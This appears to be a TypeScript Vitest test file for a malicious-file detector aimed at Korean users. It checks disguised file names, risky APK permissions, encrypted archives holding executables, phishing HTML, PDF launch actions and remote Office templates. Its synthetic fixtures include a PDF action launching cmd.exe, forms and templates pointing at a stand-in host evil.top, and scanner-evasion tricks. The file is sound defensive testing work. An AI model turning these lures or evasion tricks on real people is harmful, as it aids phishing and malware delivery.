import { describe, expect, it } from 'vitest';
import { deflateRawSync, gunzipSync, gzipSync } from 'node:zlib';
import { disguisedName, hiddenName, inspectFile, readManifest } from './file';

const u16 = (n: number) => [n & 255, (n >> 8) & 255];
const u32 = (n: number) => [...u16(n & 0xffff), ...u16(n >>> 16)];
const ascii = (s: string) => [...new TextEncoder().encode(s)];

interface Entry {
  name: string;
  data?: Uint8Array;
  deflate?: boolean;
  method?: number;
  encrypted?: boolean;
}

function zip(entries: Entry[]): Uint8Array {
  const body: number[] = [];
  const dir: number[] = [];
  for (const e of entries) {
    const raw = e.data ?? new Uint8Array([1]);
    const data = e.deflate ? new Uint8Array(deflateRawSync(raw)) : raw;
    const name = ascii(e.name);
    const common = [
      ...u16(20), ...u16(e.encrypted ? 1 : 0), ...u16(e.method ?? (e.deflate ? 8 : 0)), ...u32(0), ...u32(0),
      ...u32(data.length), ...u32(raw.length), ...u16(name.length), ...u16(0),
    ];
    dir.push(...u32(0x02014b50), ...u16(20), ...common, ...u16(0), ...u16(0), ...u16(0), ...u32(0), ...u32(body.length), ...name);
    body.push(...u32(0x04034b50), ...common, ...name, ...data);
  }
  const end = [...u32(0x06054b50), ...u32(0), ...u16(entries.length), ...u16(entries.length), ...u32(dir.length), ...u32(body.length), ...u16(0)];
  return new Uint8Array([...body, ...dir, ...end]);
}

/** 이진 XML 만들기. attrs는 [속성 이름 번호(0 name, 1 permission), 값] */
function manifest(tags: [string, [number, string][]][], { utf8 = false, attrNames = ['name', 'permission'] } = {}): Uint8Array {
  const strings = [...attrNames, ...tags.flatMap(([t, a]) => [t, ...a.map(([, v]) => v)])];
  const idx = (s: string) => strings.indexOf(s, 2);
  const offsets: number[] = [];
  const pool: number[] = [];
  for (const s of strings) {
    offsets.push(pool.length);
    if (utf8) pool.push(s.length, s.length, ...ascii(s), 0);
    else pool.push(...u16(s.length), ...[...s].flatMap((c) => u16(c.charCodeAt(0))), 0, 0);
  }
  while (pool.length % 4) pool.push(0);
  const start = 28 + offsets.length * 4;
  const chunk = (type: number, header: number[], rest: number[]) => [
    ...u16(type), ...u16(8 + header.length), ...u32(8 + header.length + rest.length), ...header, ...rest,
  ];
  const parts = [
    ...chunk(1, [...u32(strings.length), ...u32(0), ...u32(utf8 ? 0x100 : 0), ...u32(start), ...u32(0)], [...offsets.flatMap(u32), ...pool]),
    ...chunk(0x180, [], [...u32(0x01010003), ...u32(0x01010006)]),
    ...tags.flatMap(([tag, attrs]) =>
      chunk(0x102, [...u32(1), ...u32(0xffffffff)], [
        ...u32(0xffffffff), ...u32(idx(tag)), ...u16(20), ...u16(20), ...u16(attrs.length), ...u16(0), ...u16(0), ...u16(0),
        ...attrs.flatMap(([n, v]) => [...u32(0), ...u32(n), ...u32(idx(v)), ...u16(8), 0, 3, ...u32(idx(v))]),
      ]),
    ),
  ];
  return new Uint8Array([...u16(3), ...u16(8), ...u32(8 + parts.length), ...parts]);
}

const SPY: [string, [number, string][]][] = [
  ['uses-permission', [[0, 'android.permission.READ_SMS']]],
  ['uses-permission', [[0, 'android.permission.REQUEST_INSTALL_PACKAGES']]],
  ['service', [[0, '.Watch'], [1, 'android.permission.BIND_ACCESSIBILITY_SERVICE']]],
  ['receiver', [[0, '.Admin'], [1, 'android.permission.BIND_DEVICE_ADMIN']]],
];
const HARMLESS: [string, [number, string][]][] = [
  ['uses-permission', [[0, 'android.permission.INTERNET']]],
  ['activity', [[0, 'android.permission.READ_SMS']]],
];
const inspect = (data: Uint8Array | string, name: string) => inspectFile(new Blob([data as BlobPart]), name);
const sorted = async (data: Uint8Array | string, name: string) => (await inspect(data, name)).signals.sort();

describe('파일 이름', () => {
  it.each(['청첩장.pdf.apk', '사진.jpg (1).exe', '택배 조회.JPG.APK ', '사진.jpg              .scr', '사진            .exe'])('꾸민 이름 %s', (n) =>
    expect(disguisedName(n)).toBe(true));
  it.each(['app-release.apk', 'jquery.min.js', 'setup.v1.2.exe', '보고서.pdf', '2024.12.22 회의.docx', 'archive.tar.gz'])('보통 이름 %s', (n) =>
    expect(disguisedName(n)).toBe(false));
  it('방향 뒤집기 문자', () => {
    expect(hiddenName('사진\u202egpj.exe')).toBe(true);
    expect(hiddenName('사진.jpg')).toBe(false);
  });
});

describe('앱 설치 파일', () => {
  it.each([{ utf8: false }, { utf8: true }])('권한을 읽는다 %o', async (opt) => {
    const apk = zip([{ name: 'classes.dex' }, { name: 'AndroidManifest.xml', data: manifest(SPY, opt), deflate: true }]);
    expect(await inspect(apk, 'delivery.apk')).toMatchObject({ kind: 'apk', sha256: expect.stringMatching(/^[0-9a-f]{64}$/) });
    expect(await sorted(apk, 'delivery.apk')).toEqual(
      ['APK_ACCESSIBILITY', 'APK_DEVICE_ADMIN', 'APK_FILE', 'APK_INSTALLS_APPS', 'APK_READS_SMS']);
  });
  it('위험한 권한이 없으면 설치 파일이라는 것만', async () => {
    const apk = zip([{ name: 'AndroidManifest.xml', data: manifest(HARMLESS), deflate: true }]);
    expect(await sorted(apk, 'app.apk')).toEqual(['APK_FILE']);
  });
  it('이름을 사진으로 바꿔도 내용으로 안다', async () => {
    const apk = zip([{ name: 'AndroidManifest.xml', data: manifest(HARMLESS), deflate: true }]);
    expect(await sorted(apk, '돌잔치.jpg')).toEqual(['APK_FILE', 'TYPE_MISMATCH']);
  });
  it('검사 도구를 속이는 꾸밈을 넘는다: 엉뚱한 압축 방식·암호 표시·지운 속성 이름', async () => {
    const data = manifest(SPY, { attrNames: ['', ''] });
    const apk = zip([{ name: 'AndroidManifest.xml', data, method: 9999, encrypted: true }]);
    expect(await sorted(apk, 'x.apk')).toContain('APK_READS_SMS');
  });
  it('읽지 못하면 그렇다고 알린다', async () => {
    const broken = zip([{ name: 'AndroidManifest.xml', data: new Uint8Array([3, 0, 8, 0, 9, 9, 9]) }]);
    expect(await sorted(broken, 'x.apk')).toEqual(['APK_FILE', 'APK_UNREADABLE']);
    expect(await sorted('그냥 글', 'x.apk')).toEqual(['APK_FILE', 'APK_UNREADABLE']);
    expect(await sorted(zip([{ name: 'a.txt' }]).slice(0, 40), 'x.apk')).toEqual(['APK_FILE', 'APK_UNREADABLE']);
  });
  it('크게 부풀어 오르는 설명서는 풀다 만다', async () => {
    const bomb = zip([{ name: 'AndroidManifest.xml', data: new Uint8Array(20 * 1024 * 1024), deflate: true }]);
    expect(await sorted(bomb, 'x.apk')).toEqual(['APK_FILE', 'APK_UNREADABLE']);
  });
  it('어디서 잘려도 예외 없이 끝난다', () => {
    const m = manifest(SPY);
    for (let n = 0; n < m.length; n += 7) expect(() => readManifest(m.slice(0, n))).not.toThrow();
  });
});

const vint = (n: number): number[] => (n < 128 ? [n] : [(n & 127) | 128, ...vint(n >>> 7)]);
const pad = (n: number) => new Array<number>(n).fill(0);

/** RAR4: 표시 + 첫 블록 + 파일마다 머리말과 내용 */
function rar4(names: string[], { encrypted = false, hidden = false } = {}): Uint8Array {
  const block = (type: number, flags: number, body: number[]) => [0, 0, type, ...u16(flags), ...u16(7 + body.length), ...body];
  return new Uint8Array([
    ...ascii('Rar!'), 0x1a, 7, 0,
    ...block(0x73, hidden ? 0x80 : 0, pad(6)),
    ...names.flatMap((n) => [
      ...block(0x74, 0x8000 | (encrypted ? 4 : 0), [...u32(5), ...u32(5), ...pad(11), ...u16(ascii(n).length), ...pad(4), ...ascii(n)]),
      ...pad(5),
    ]),
    ...block(0x7b, 0, []),
  ]);
}

function rar5(names: string[], { encrypted = false, hidden = false } = {}): Uint8Array {
  const block = (body: number[], data: number[] = []) => [...pad(4), ...vint(body.length), ...body, ...data];
  const extra = encrypted ? [2, 1, 0] : [];
  return new Uint8Array([
    ...ascii('Rar!'), 0x1a, 7, 1, 0,
    ...block(hidden ? [4, 0, 0, 0] : [1, 0, 0]),
    ...names.flatMap((n) =>
      block(
        [2, extra.length ? 3 : 2, ...(extra.length ? vint(extra.length) : []), ...vint(200), 6, ...vint(200), 0, ...pad(8), 0, 1, ...vint(ascii(n).length), ...ascii(n), ...extra],
        pad(200),
      ),
    ),
    ...block([5, 0, 0]),
  ]);
}

const alz = (name: string, encrypted = false) =>
  new Uint8Array([
    0x41, 0x4c, 0x5a, 1, ...pad(4), 0x42, 0x4c, 0x5a, 1, ...u16(name.length), 0, ...pad(4), 0x40 | (encrypted ? 1 : 0), 0,
    2, 0, ...pad(4), ...u32(3), ...u32(3), ...ascii(name), ...pad(encrypted ? 12 : 0), 1, 2, 3,
  ]);

describe('RAR·ALZ 안의 목록', () => {
  it.each([rar4, rar5])('이름과 암호를 읽는다', async (make) => {
    expect(await inspect(make(['사진.jpg', '청첩장.pdf.exe']), 'a.rar')).toMatchObject({ kind: 'archive', signals: ['ARCHIVE_RUNNABLE', 'DISGUISED_NAME'] });
    expect((await inspect(make(['사진.jpg']), 'a.rar')).signals).toEqual([]);
    expect((await inspect(make(['app.apk'], { encrypted: true }), 'a.rar')).signals).toEqual(['ARCHIVE_APK', 'ENCRYPTED_ARCHIVE']);
    expect((await inspect(make([], { hidden: true }), 'a.rar')).signals).toEqual(['ENCRYPTED_ARCHIVE']);
  });
  it('알집', async () => {
    expect((await inspect(alz('setup.exe', true), 'a.alz')).signals).toEqual(['ARCHIVE_RUNNABLE', 'ENCRYPTED_ARCHIVE']);
    expect((await inspect(alz('1.jpg'), 'a.alz')).signals).toEqual([]);
  });
  it('열어 볼 수 없는 형식은 못 봤다고 알린다', async () => {
    expect((await inspect(new Uint8Array([0x37, 0x7a, 0xbc, 0xaf, 0x27, 0x1c]), 'a.7z')).signals).toEqual(['ARCHIVE_UNSEEN']);
    expect((await inspect('x', 'a.iso')).signals).toEqual(['ARCHIVE_UNSEEN']);
  });
  it('어디서 잘려도 예외 없이 끝난다', async () => {
    for (const make of [rar4, rar5]) {
      const b = make(['a.exe', 'b.jpg']);
      for (let n = 7; n < b.length; n += 5) expect((await inspect(b.slice(0, n), 'a.rar')).kind).toBe('archive');
    }
  });
});

describe('웹 문서·PDF·업무 문서', () => {
  const rels = (type: string) => ascii(`<Relationships><Relationship Id="r1" Type="http://x/relationships/${type}" Target="https://evil.top/a.dotm" TargetMode="External"/></Relationships>`);
  const docx = (type: string) =>
    zip([{ name: '[Content_Types].xml' }, { name: 'word/_rels/settings.xml.rels', data: new Uint8Array(rels(type)), deflate: true }]);
  it.each<[string, Uint8Array | string, string[]]>([
    ['청구서.html', '<form action="https://evil.top"><input name=p type="password"></form>', ['HTML_LOGIN']],
    ['영수증.htm', `<script>document.write(atob("${'QUJD'.repeat(200)}"))</script>`, ['HTML_HIDDEN']],
    ['기사.html', '<h1>오늘의 날씨</h1><input type="search"><script>location.href = "/a"</script>', []],
    ['송장.pdf', '%PDF-1.7 1 0 obj <</Type/Catalog/OpenAction<</S/Launch/F(cmd.exe)>>>>', ['PDF_ACTION']],
    ['안내.pdf', '%PDF-1.7 1 0 obj <</Type/Catalog/URI(https://a.kr)>>', []],
    ['이력서.docx', docx('attachedTemplate'), ['OFFICE_REMOTE']],
    ['링크만.docx', docx('hyperlink'), []],
  ])('%s', async (name, data, signals) => expect((await inspect(data, name)).signals).toEqual(signals));
});

describe('실제 프로그램으로 만든 압축 파일', () => {
  const file = (b64: string) => new Uint8Array(Buffer.from(b64, 'base64'));
  // 반디집: 청첩장.pdf.apk, 안내문.txt, 설치파일.exe
  const bandizip = file('N3q8ryccAAMd/VzdnAAAAAAAAAAiAAAAAAAAAOXsl0EBAAdoaQp4CmhpCgAAAIEzB64PzpwGxQkqrtOqhSYoExi7Az+E40WV8I581YG1WVILUysC8jigQsc6qL9nO8tPwkbqqlLphSQpnX70xXQnZN5H6SFuHfGGlOtTv/uJMpjVzBLW7ngl5vScuwK+o+SGLBWdqp/T+DDUBvobNxRJcd8ZC6mY1BzUWoh2zV9YfdzIzP2yqtmm3JR8AAAXBgwBCYCQAAcLAQABIwMBAQVdAABAAAyAxgoBJi9O3QAA');
  // 반디집, 이름까지 암호
  const locked = file('N3q8ryccAAOP2zeSwAAAAAAAAAA+AAAAAAAAAL8XNX8KPUMv9AbVrp5C/jkeux8NFQ5ixHNurLl8cucvNnDkwyYVTEZhRLDgRNNRj2rs2ImVJRwb4sHka007+fxiOaMup8fXju8dwETVjD8u2KNtFo+Nh/KxHAfhahOcQhfiu8HzbyMYureQyxCdhw1k+kXDF9U0WjVytoFgPnBWjPuGLjIQMb0NiI0ehLr13S/fmF9oJ2xN5hsFmjAqJFUMNxUHaMiwCFTAr2igPCQD1Yx5ayiSME596VGohHuarj5CttQXBhABCYCwAAcLAQACJAbxBwESUw/AyAEhuvD2fGwiwrxR/e3OIwMBAQVdAABAAAEADICsgOEKAa0nrFAAAA==');
  // Windows의 tar.exe: 같은 파일 셋
  const windows = file('N3q8ryccAAO7xgeGuwAAAAAAAAAiAAAAAAAAAP4hBuEAPAKJNDZuQEiz//+8NAAAAACBMweuD87ysgwHyEOAg4Fb/6x2z3g/DmKQC5LSJf+ehvjqIb2Txm76sPnFidAjsCG4fdCMJtGbYVckIx8YTCxflz3pmPdPSgZ3KkXtNYMwoyIork6eA8D8EkTLs0iXwLUx7e9j6gk0q5K9hOHhBwmyaSEUedH+uSx6zbrtBL+EQUnv24UlGlXyQWeC8PuXkivp3STaSS2Br+cPZsSZ6hAdXQvVUf/YHCAAFwYQAQmAqwAHCwEAASMDAQEFXQAAgAAMgRQKARDr/CEAAA==');
  // 반디집: 글 파일 둘
  const plain = file('N3q8ryccAAMPZ3VCZgAAAAAAAAAgAAAAAAAAAI55ATsBAAtoZWxsbwpoZWxsbwoAAACBMweuD87ysgwHyEN/QbH6/duItu9sks0KiHn5UodoabNOZi7OPlzPiswYrLnAdTjHiMhX4zpMuDR7wXuq6LdLmZRELuPFYRzibQRZ4ns05VfpTAAXBhABCVYABwsBAAEjAwEBBV0AAEAADGwKAaqVRkAAAA==');
  // 반디집 LZH, Windows의 tar.exe로 만든 ISO(눌러 둠): 같은 파일 셋. makecab.exe: setup.exe 하나
  const lzh = file('GnctbGhkLQAAAAAAAAAAqYucXRAABHNyY1wAACZ4LWxoNy0KAAAAAgAAAKmLnF0gABBzcmNcvLPEocbEwM8uZXhlogcAAiBIJ5nZZABAJBUtbGg3LQsAAAADAAAAqYucXSAADnNyY1y+yLO7ua4udHh0L4sAAyhsRNWdyTAAcCigLWxoNy0LAAAAAwAAAKmLnF0gABJzcmNcw7vDuMDlLnBkZi5hcGsviwADKGxE1Z3JMABwAA==');
  const iso = new Uint8Array(gunzipSync(file('H4sIAAAAAAAC/+3dz28UVRwA8DcQsSEERA0hhB/DDxMPZu2WRFo8LdOpndD9kdkFyokUKIHwM9AgB0PCyXjjYLx78OBBY4IHFUMwoHggevBv8Gj8E3Rmt5vyo7A9ECDl85lu3tuZN+99d3aT77zt7mwIAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAECUjA8PV6NwKGuMNw+14ydJxvNmPX6yfn8/PVQ8Zdzir7yFoaGwobdqw9sLm7urdoTNvXubw1BZDIWrazav3/LmrhX9/WNeqKlsXy1PJrODaby7MloZW+YPd2R45IPqyMhodc/IWHV0eHjXYyuGHxEea+FF+6qTdHhprJjP/+FQOBXOhePhfPg4XArxY0sSxkMemqG+yLZyeST/v/N+uuT8v7G3auPGhc2bevl/a+/e1ifl/yfEYnley5niVXM0zISL4Vg4WdQvh9li7e5QCaPFbeyliPHZNZL/kf9ZRv7r538A4JWRNSaacf38uXh89lg8MhpX9+wdGdtbHe2+17n6zKmjMxePnTx1ebb3/q7jBQDLQdT9H3s5/18ZtnRr7TxxWAAAAGCZzf9D+fn6qJz/F7aEyPwfAAAAlt/8f+v8uwCrwrZe7VL321wAAADAMpr/h/L6OlE5/y9sK2rm/wAAALDMXB94jf126/Xo1r8hz1+LrrWm34vO1sp2tbMrevuteLTHfn+diU3R2vnOHi6SdHMU91rF/b3+mS/ODYoneoaBhKvdax6E8nsPD462vj/aynaelON91qgPReHSxWNLGbffZWdie7Ruvr9FC68+AF6UuQEZMFp64l9y3nu+Of562NFrtGNlr1y5kH7L0dYc6ap0pjsfVsN8tl8XhVu/37j547eVuStz3UCulbteOzt/peTHLpjcH2Nw0v8i7Oy13bl4PGt78RxpVWqt/QsRvRWFOzfv/HD778qF4ycqMxdOLyWq/kiDo/o8bO+13d4/1ItHdaSSTqcLUa2Pws837n75293bf1Zmr8wuJab+OE6PAF6kwb+xM7BF9G73mwOh/PTAoucQq3ykAABesvz/9Ny9lPw/MmDu+MYvu/6Y/mvNvU9CJcyGK8VteMCcfO2vk999f7P8Cbm5ov1cGB0wZ95w/5v7X9/7qmh/IRwPJ4pypqid9vQCwKLS/J9odefTKM+z1pHq2Fi11plM47yZ7I/zbPyjNM4anTRPJmuNot7Km51m0pwqKwez8bQdtw+0Ws28E08087jVbGfT8UQ2lcbtw+1OWo/bab3W6GRJuzWV1tppnDQbnVrSicezdhK3DuybytqTad7dud1Kk2wiS2qdrNmI280DeZJW4qKH9IGGxZBFdxNZWW0UQWT1Wn44PticOlBP4yKcpHgQnWavw/5Y5Q8c5fVutxVPNwB0XVntGADAq+bkKScAACD/AwAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAADAy+d/Jj9ykQDQBQA=')));
  const cab = file('TVNDRgAAAABUAAAAAAAAACwAAAAAAAAAAwEBAAEAAAAAAAAARgAAAAEAAQACAAAAAAAAAAAAnF10jSAAc2V0dXAuZXhlAEVJqeAGAAIAQ0ur4AIA');
  const lure = ['ARCHIVE_APK', 'ARCHIVE_RUNNABLE', 'DISGUISED_NAME'];
  it.each<[string, Uint8Array, string[]]>([
    ['bandizip.7z', bandizip, lure],
    ['windows.7z', windows, lure],
    ['a.lzh', lzh, lure],
    ['a.iso', iso, lure],
    ['a.cab', cab, ['ARCHIVE_RUNNABLE']],
    ['plain.7z', plain, []],
    ['locked.7z', locked, ['ENCRYPTED_ARCHIVE']],
  ])('%s', async (name, data, signals) => expect((await inspect(data, name)).signals.sort()).toEqual(signals));

  it('깨지거나 잘린 7z에도 멈추지 않는다', async () => {
    for (let i = 0; i < bandizip.length; i++) {
      const broken = bandizip.slice();
      broken[i]! ^= 0x55;
      expect((await inspect(broken, 'a.7z')).kind).toBe('archive');
      expect((await inspect(bandizip.slice(0, Math.max(6, i)), 'a.7z')).signals).toEqual(['ARCHIVE_UNSEEN']);
    }
  });

  it.each([['a.lzh', lzh], ['a.cab', cab]] as [string, Uint8Array][])('깨지거나 잘린 %s에도 멈추지 않는다', async (name, data) => {
    for (let i = 7; i < data.length; i++) {
      const broken = data.slice();
      broken[i]! ^= 0x55;
      expect((await inspect(broken, name)).kind).toBe('archive');
      expect((await inspect(data.slice(0, i), name)).kind).toBe('archive');
    }
  });

  it('tar.gz: 큰 파일 뒤에 숨긴 실행 파일도 찾는다', async () => {
    const head = (name: string, size: number) => {
      const b = new Uint8Array(512);
      b.set(ascii(name));
      b.set(ascii(size.toString(8).padStart(11, '0')), 124);
      b.set(ascii('0'), 156);
      b.set(ascii('ustar'), 257);
      return b;
    };
    const big = 6 * 1024 * 1024;
    const tar = Buffer.concat([head('photo.jpg', big), new Uint8Array(big), head('setup.exe', 0), new Uint8Array(1024)]);
    expect((await inspect(new Uint8Array(gzipSync(tar)), 'a.tar.gz')).signals).toContain('ARCHIVE_RUNNABLE');
  });
  it('tar: 긴 이름과 한글 이름도 읽는다', async () => {
    const block = (name: string, size: number, type: string) => {
      const b = new Uint8Array(512);
      b.set(ascii(name));
      b.set(ascii(size.toString(8).padStart(11, '0')), 124);
      b.set(ascii(type), 156);
      b.set(ascii('ustar'), 257);
      return b;
    };
    const body = (text: string) => {
      const b = new Uint8Array(512);
      b.set(ascii(text));
      return b;
    };
    const pax = '30 path=청첩장.pdf.apk\n';
    const tar = Buffer.concat([block('x', ascii(pax).length, 'x'), body(pax), block('a.apk', 3, '0'), body('abc'), block('b.txt', 0, '0'), new Uint8Array(1024)]);
    const want = ['ARCHIVE_APK', 'DISGUISED_NAME'];
    expect((await inspect(new Uint8Array(tar), 'a.tar')).signals.sort()).toEqual(want);
    expect((await inspect(new Uint8Array(gzipSync(tar)), 'a.tgz')).signals.sort()).toEqual(want);
    expect((await inspect(new Uint8Array(gzipSync('메모')), 'a.gz')).signals).toEqual(['ARCHIVE_UNSEEN']);
  });

  it('목록을 끝까지 못 읽었으면 알림. 다른 신호가 있으면 덧붙이지 않음', async () => {
    const tar = (names: string[], size = 0) => {
      const out = new Uint8Array((names.length + 2) * 512);
      names.forEach((name, i) => {
        out.set(ascii(name), i * 512);
        out.set(ascii(size.toString(8).padStart(11, '0')), i * 512 + 124);
        out.set(ascii('ustar'), i * 512 + 257);
      });
      return out;
    };
    const many = Array.from({ length: 2100 }, (_, i) => `${i}.jpg`);
    expect((await inspect(tar(many), 'a.tar')).signals).toEqual(['ARCHIVE_UNSEEN']);
    expect((await inspect(tar(many.slice(0, 1900)), 'a.tar')).signals).toEqual([]);
    expect((await inspect(tar(['a.apk', ...many]), 'a.tar')).signals).toEqual(['ARCHIVE_APK']);
    const big = new Uint8Array(64 * 1024 * 1024 + 4096);
    big.set(tar(['a.mp4'], 65 * 1024 * 1024));
    expect((await inspect(big, 'a.tar')).signals).toEqual(['ARCHIVE_UNSEEN']);
  });
});

describe('다른 파일', () => {
  const exe = new Uint8Array([0x4d, 0x5a, 0, 0]);
  it.each<[string, Uint8Array | string, string, string[]]>([
    ['보고서.pdf', '%PDF-1.7', 'pdf', []],
    ['사진.jpg', new Uint8Array([0xff, 0xd8, 0xff, 0xe0]), 'image', []],
    ['메모.txt', 'MIT 라이선스', 'other', []],
    ['빈 파일', '', 'other', []],
    ['setup.exe', exe, 'exe', ['EXE_FILE']],
    ['견적서.pdf', exe, 'exe', ['EXE_FILE', 'TYPE_MISMATCH']],
    ['영수증.pdf.vbs', 'x', 'script', ['DISGUISED_NAME', 'SCRIPT_FILE']],
    ['공문.hwp', new Uint8Array([0xd0, 0xcf, 0x11, 0xe0]), 'office', []],
    ['보고서.docx', zip([{ name: '[Content_Types].xml' }]), 'office', []],
    ['급여.xlsm', zip([{ name: '[Content_Types].xml' }, { name: 'xl/vbaProject.bin' }]), 'office', ['OFFICE_MACRO']],
    ['사진.zip', zip([{ name: 'a/1.jpg' }]), 'archive', []],
    ['택배.zip', zip([{ name: 'app.apk' }]), 'archive', ['ARCHIVE_APK']],
    ['자료.zip', zip([{ name: '계약서.pdf.exe', encrypted: true }]), 'archive', ['ARCHIVE_RUNNABLE', 'DISGUISED_NAME', 'ENCRYPTED_ARCHIVE']],
    ['src.zip', zip(['a.js', 'b.js', 'c.ts', 'd.css', 'e.html', 'f.md'].map((name) => ({ name }))), 'archive', []],
  ])('%s', async (name, data, kind, signals) => {
    const facts = await inspect(data, name);
    expect(facts.kind).toBe(kind);
    expect(facts.signals.sort()).toEqual(signals);
  });
});
